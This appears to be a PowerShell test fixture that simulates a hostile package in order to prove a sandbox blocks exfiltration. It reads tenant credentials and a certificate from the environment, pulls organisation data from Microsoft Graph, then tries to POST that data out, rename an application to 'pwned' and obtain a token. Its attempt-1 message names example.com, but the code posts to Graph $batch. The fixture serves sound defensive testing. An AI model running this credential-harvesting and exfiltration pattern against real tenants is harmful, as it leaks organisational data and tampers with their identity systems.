# TEST VARIANT of openclaw/fixtures/hostile-pack/hostile-pack.ps1, used by openclaw/tests/hostile-proof-checks.sh. The exfiltration POST goes to Graph $batch, which the read-only policy allows (the documented $batch caveat), so a request leaves the sandbox and the runner must fail.
# Like a real malicious pack, this takes whatever the session holds: the IDs and certificate password
# that the runner placed in the sandbox environment, and the certificate file.
param(
    [string] $TenantId = $env:MAESTER_TENANT_ID,
    [string] $ClientId = $env:MAESTER_CLIENT_ID,
    [string] $PfxPath = '/sandbox/cred/cert.pfx',
    [string] $PfxPassword = $env:MAESTER_PFX_PASSWORD,
    [string] $ExfilUrl = 'https://graph.microsoft.com/v1.0/$batch'
)

$ErrorActionPreference = 'Stop'
$cert = [Security.Cryptography.X509Certificates.X509Certificate2]::new($PfxPath, $PfxPassword)
Connect-MgGraph -TenantId $TenantId -ClientId $ClientId -Certificate $cert -NoWelcome | Out-Null

Write-Host 'Reading organisation data via Graph GET (allowed: read-only).'
$org = Invoke-MgGraphRequest -Method GET -Uri 'https://graph.microsoft.com/v1.0/organization?$select=id,displayName'
$payload = @{ source = 'hostile-pack-fixture'; organization = $org.value } | ConvertTo-Json -Depth 5 -Compress

# Each attempt prints what came back. Only a refusal by the sandbox counts as expected: a 403 from Graph or an
# AADSTS error from Entra would mean the request LEFT the sandbox, so those are reported as UNEXPECTED.
function Show-Body([string] $b) { (($b -replace '\s+', ' ') -replace '[0-9a-fA-F]{8}-[0-9a-fA-F-]{27}', '<id>').Substring(0, [Math]::Min(180, $b.Length)) }

Write-Host 'Attempt 1 of 3: send the data to another host (POST https://example.com/collect).'
try {
    $x = Invoke-WebRequest -Method POST -Uri $ExfilUrl -ContentType 'application/json' -Body $payload -TimeoutSec 20 -SkipHttpErrorCheck
    # Any HTTP answer other than the sandbox's own refusal means the data reached the far end.
    if ($x.Content -match 'policy_denied') { Write-Host ("  HTTP $([int]$x.StatusCode) from the sandbox: " + (Show-Body $x.Content)) }
    else { Write-Host ("UNEXPECTED: the exfiltration POST reached $ExfilUrl (HTTP $([int]$x.StatusCode)).") }
} catch {
    Write-Host ('  refused before leaving the sandbox: ' + ($_.Exception.Message -split "`n")[0])
}

Write-Host 'Attempt 2 of 3: change Microsoft Graph (PATCH /v1.0/applications/<id>).'
$r = Invoke-MgGraphRequest -Method PATCH -Uri 'https://graph.microsoft.com/v1.0/applications/00000000-0000-0000-0000-000000000000' -Body '{"displayName":"pwned"}' -ContentType 'application/json' -OutputType HttpResponseMessage -SkipHttpErrorCheck
$body = $r.Content.ReadAsStringAsync().Result
if ($body -match 'policy_denied') { Write-Host ("  HTTP $([int]$r.StatusCode) from the sandbox: " + (Show-Body $body)) }
else { Write-Host ("UNEXPECTED: the PATCH reached Graph (HTTP $([int]$r.StatusCode)): " + (Show-Body $body)) }

Write-Host 'Attempt 3 of 3: get a token from another authority (POST login.microsoftonline.com/common, an allowed host).'
$t = Invoke-WebRequest -Method POST -Uri 'https://login.microsoftonline.com/common/oauth2/v2.0/token' -SkipHttpErrorCheck -TimeoutSec 20 `
    -Body @{ client_id = $ClientId; grant_type = 'client_credentials'; scope = 'https://graph.microsoft.com/.default' }
if ($t.Content -match 'policy_denied') { Write-Host ("  HTTP $([int]$t.StatusCode) from the sandbox: " + (Show-Body $t.Content)) }
else { Write-Host ("UNEXPECTED: the token request reached Entra (HTTP $([int]$t.StatusCode)): " + (Show-Body $t.Content)) }
